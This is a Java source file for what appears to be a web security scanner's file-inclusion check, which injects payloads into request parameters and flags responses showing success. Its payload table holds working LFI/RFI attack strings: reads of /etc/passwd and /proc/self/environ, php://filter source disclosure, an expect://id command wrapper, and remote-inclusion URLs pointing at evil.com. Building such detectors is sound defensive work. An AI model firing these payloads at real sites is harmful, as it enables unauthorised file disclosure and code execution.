package com.ironsuite.core.scanner;

import com.ironsuite.core.HttpRequestResponse;
import java.nio.charset.StandardCharsets;
import java.util.*;
import java.util.regex.Pattern;

/**
 * Local/Remote File Inclusion (LFI/RFI) scanner.
 * Active: injects file inclusion payloads, detects OS file contents and PHP wrappers.
 * CWE-98: Improper Control of Filename for Include/Require Statement.
 */
public class FileInclusionCheck implements ScanCheck {

    private boolean enabled = true;

    private static final String[][] PAYLOADS_AND_INDICATORS = {
            {"/etc/passwd", "root:x:", "root:*:"},
            {"c:\\windows\\win.ini", "[fonts]", "[extensions]"},
            {"php://filter/convert.base64-encode/resource=index.php", "PD9waH", "PHBocA"},
            {"data://text/plain;base64,SSBhbSB0ZXN0", "I am test", null},
            {"php://input", null, null},
            {"expect://id", "uid=", null},
            {"/proc/self/environ", "PATH=", "DOCUMENT_ROOT"},
            {"\\\\evil.com\\share\\evil.php", null, null},  // RFI via UNC
            {"http://evil.com/rfi-test.txt", "ironsuite-rfi-canary", null}
    };

    @Override public String getName() { return "File Inclusion (LFI/RFI)"; }
    @Override public String getDescription() { return "Detects local and remote file inclusion via PHP wrappers, direct paths, and RFI payloads"; }
    @Override public String getCweId() { return "CWE-98"; }
    @Override public boolean isEnabled() { return enabled; }
    @Override public void setEnabled(boolean e) { this.enabled = e; }

    @Override
    public List<ScanIssue> doPassiveScan(HttpRequestResponse reqResp) {
        return Collections.emptyList();
    }

    @Override
    public List<ScanIssue> doActiveScan(HttpRequestResponse baseReq, IScanCallback callback) {
        List<ScanIssue> issues = new ArrayList<>();
        Map<String, String> params = extractParams(baseReq);
        if (params.isEmpty()) return issues;

        for (String paramName : params.keySet()) {
            if (callback.isAborted()) break;
            for (String[] entry : PAYLOADS_AND_INDICATORS) {
                if (callback.isAborted()) break;
                String payload = entry[0];
                HttpRequestResponse req = injectParam(baseReq, paramName, payload);
                HttpRequestResponse resp = callback.sendRequest(req);
                if (resp == null || resp.getResponseBody() == null) continue;

                String body = new String(resp.getResponseBody(), StandardCharsets.UTF_8);

                for (int i = 1; i < entry.length; i++) {
                    if (entry[i] != null && body.contains(entry[i])) {
                        boolean isRfi = payload.startsWith("http://") || payload.startsWith("\\\\");
                        String type = isRfi ? "Remote File Inclusion (RFI)" : "Local File Inclusion (LFI)";
                        issues.add(new ScanIssue(type,
                                "Parameter '" + paramName + "' is vulnerable to file inclusion. " +
                                        "Payload: " + payload + ". Indicator: '" + entry[i] + "'",
                                baseReq.getUrl(), Severity.HIGH, Confidence.CERTAIN,
                                "Never use user input in file include paths. Use an allowlist of permitted files.",
                                "CWE-98", resp));
                        return issues;
                    }
                }

                // Check for base64-encoded PHP source (php://filter)
                if (payload.contains("php://filter") && body.matches(".*[A-Za-z0-9+/]{50,}={0,2}.*")) {
                    issues.add(new ScanIssue("Local File Inclusion (LFI) — PHP Source Disclosure",
                            "Parameter '" + paramName + "' revealed base64-encoded PHP source via php://filter.",
                            baseReq.getUrl(), Severity.HIGH, Confidence.FIRM,
                            "Disable PHP stream wrappers. Validate file paths with an allowlist.",
                            "CWE-98", resp));
                    return issues;
                }
            }
        }
        return issues;
    }

    private Map<String, String> extractParams(HttpRequestResponse req) {
        Map<String, String> params = new LinkedHashMap<>();
        String url = req.getUrl();
        if (url != null && url.contains("?")) {
            for (String pair : url.substring(url.indexOf('?') + 1).split("&")) {
                String[] kv = pair.split("=", 2);
                if (kv.length == 2) params.putIfAbsent(kv[0], kv[1]);
            }
        }
        byte[] body = req.getRequestBody();
        if (body != null && body.length > 0) {
            String b = new String(body);
            if (!b.startsWith("{") && !b.startsWith("<")) {
                for (String pair : b.split("&")) {
                    String[] kv = pair.split("=", 2);
                    if (kv.length == 2) params.putIfAbsent(kv[0], kv[1]);
                }
            }
        }
        return params;
    }

    private HttpRequestResponse injectParam(HttpRequestResponse base, String paramName, String value) {
        HttpRequestResponse clone = base.copy();
        String url = clone.getUrl();
        if (url != null && url.contains(paramName + "=")) {
            clone.setUrl(url.replaceAll(Pattern.quote(paramName) + "=[^&]*", paramName + "=" + value));
        }
        byte[] body = base.getRequestBody();
        if (body != null && body.length > 0) {
            String b = new String(body);
            if (b.contains(paramName + "=")) {
                clone.setRequestBody(b.replaceAll(Pattern.quote(paramName) + "=[^&]*",
                        paramName + "=" + value).getBytes());
            }
        }
        return clone;
    }
}
